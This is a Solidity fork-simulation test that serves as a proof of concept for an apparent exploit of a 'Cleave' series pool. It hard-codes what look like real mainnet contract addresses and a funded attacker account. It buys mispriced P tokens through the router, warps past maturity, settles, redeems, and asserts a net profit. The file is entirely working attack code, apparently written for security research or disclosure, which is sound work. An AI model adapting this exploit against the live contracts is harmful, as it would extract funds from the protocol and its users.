// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

// Self-contained fork simulation for EX-144 (Cleave s4 N/P v4 pool mispricing).
// Mirrors the campaign PoC at waves/wave_22/work/cleave/fuzz/test/Cleave.t.sol.
interface Vm {
    function prank(address) external;
    function warp(uint256) external;
    function store(address, bytes32, bytes32) external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}
interface ISeries {
    function maturity() external view returns (uint256);
    function strike() external view returns (uint256);
    function settled() external view returns (bool);
    function f() external view returns (uint256);
    function settledPrice() external view returns (uint256);
    function P() external view returns (address);
    function N() external view returns (address);
    function collateralToken() external view returns (address);
    function collateral() external view returns (uint256);
    function settle() external;
    function redeem(uint256 pAmount, uint256 nAmount) external;
}
interface IRouter {
    struct PoolKey { address currency0; address currency1; uint24 fee; int24 tickSpacing; address hooks; }
    function buyPWithToken(ISeries series, PoolKey calldata key, uint256 collateralAmount, uint256 minPOut, uint256 deadline) external returns (uint256 pOut);
}

contract CleavePoC {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    event log_named_uint(string key, uint256 val);

    address constant USDS = 0xdC035D45d973E3EC169d2276DDab16f1e407384F;
    address constant SERIES = 0x9799236cfe61625f14ddDbCee7f6Dd7de5d158d2;
    address constant P = 0xD2Bd918435F3DB43f6b04d5AF6831a6b2eAE4D71;
    address constant N = 0x518044329ECF82D3C0584E98E914Da1aa0dbb712;
    address constant ROUTER = 0x7E7F3dCF8a00A06e526e0a21e0f120e4273A3498;
    address constant ATTACKER = 0x000000000000000000000000000000000000a11c;

    function test_cleave_s4_extract_20() public {
        uint256 t0 = block.timestamp;
        bytes32 slot = keccak256(abi.encode(ATTACKER, uint256(2)));
        vm.store(USDS, slot, bytes32(uint256(100e18)));
        emit log_named_uint("block.timestamp at fork", t0);
        emit log_named_uint("series maturity", ISeries(SERIES).maturity());
        emit log_named_uint("series collateral", ISeries(SERIES).collateral());
        emit log_named_uint("usds before", IERC20(USDS).balanceOf(ATTACKER));
        vm.prank(ATTACKER);
        IERC20(USDS).approve(ROUTER, type(uint256).max);
        IRouter.PoolKey memory key = IRouter.PoolKey({currency0: N, currency1: P, fee: 10000, tickSpacing: 200, hooks: address(0)});
        uint256 g0 = gasleft();
        vm.prank(ATTACKER);
        uint256 pOut = IRouter(ROUTER).buyPWithToken(ISeries(SERIES), key, 20e18, 0, block.timestamp);
        uint256 gasBuy = g0 - gasleft();
        uint256 pBal = IERC20(P).balanceOf(ATTACKER);
        emit log_named_uint("P out (reported)", pOut);
        emit log_named_uint("P balance attacker", pBal);
        emit log_named_uint("N balance attacker", IERC20(N).balanceOf(ATTACKER));
        emit log_named_uint("gas buyPWithToken", gasBuy);
        vm.warp(ISeries(SERIES).maturity() + 120);
        uint256 g1 = gasleft();
        ISeries(SERIES).settle();
        uint256 gasSettle = g1 - gasleft();
        emit log_named_uint("settle ok", 1);
        emit log_named_uint("gas settle", gasSettle);
        emit log_named_uint("settledPrice", ISeries(SERIES).settledPrice());
        emit log_named_uint("f", ISeries(SERIES).f());
        uint256 g2 = gasleft();
        vm.prank(ATTACKER);
        ISeries(SERIES).redeem(pBal, 0);
        uint256 gasRedeem = g2 - gasleft();
        emit log_named_uint("gas redeem", gasRedeem);
        uint256 afterBal = IERC20(USDS).balanceOf(ATTACKER);
        emit log_named_uint("usds after redeem", afterBal);
        emit log_named_uint("net profit vs initial 100 USDS", afterBal - 100e18);
        require(afterBal > 100e18, "no profit");
    }
}
